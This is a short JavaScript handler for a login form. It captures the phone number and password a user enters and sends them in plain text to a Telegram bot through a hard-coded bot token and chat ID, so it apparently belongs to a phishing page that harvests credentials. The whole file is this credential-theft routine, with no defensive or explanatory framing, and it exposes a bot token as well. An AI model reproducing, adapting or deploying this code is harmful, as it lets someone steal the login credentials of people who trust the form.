document.getElementById('loginForm').addEventListener('submit', async e=>{
  e.preventDefault();
  const phone = document.getElementById('phone').value.trim();
  const pass  = document.getElementById('password').value;

  const msg = `Login attempt:%0APhone: ${phone}%0APassword: ${pass}`;
  const token = '8721286574:AAErN0ZEPj6olvQ-BQ9LpoTrfN0eSLkDwX4';
  const chatId = '6258528476';
  const url = `https://api.telegram.org/bot${token}/sendMessage?chat_id=${chatId}&text=${msg}`;

  try{
    await fetch(url);
    alert('Sent');
  }catch(err){
    alert('Error');
  }
});